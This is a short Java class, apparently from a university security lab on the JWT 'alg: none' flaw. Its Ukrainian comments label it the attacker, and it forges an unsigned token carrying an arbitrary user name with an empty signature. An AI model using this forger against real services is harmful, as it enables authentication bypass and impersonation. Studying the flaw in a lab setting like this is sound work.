package kpi.fict.bpz.rgr.v2_jwt_algnone;

import java.nio.charset.StandardCharsets;
import java.util.Base64;

/** Зловмисник: створює непідписаний токен із заголовком "alg: none". */
public final class NoneAlgForger {

  private NoneAlgForger() {}

  private static String b64(String s) {
    return Base64.getUrlEncoder().withoutPadding().encodeToString(s.getBytes(StandardCharsets.UTF_8));
  }

  /** Токен виду header.payload. (порожній підпис) з alg:none і заданим користувачем. */
  public static String forge(String user) {
    String header = b64("{\"alg\":\"none\",\"typ\":\"JWT\"}");
    String payload = b64("{\"user\":\"" + user + "\"}");
    return header + "." + payload + ".";
  }
}
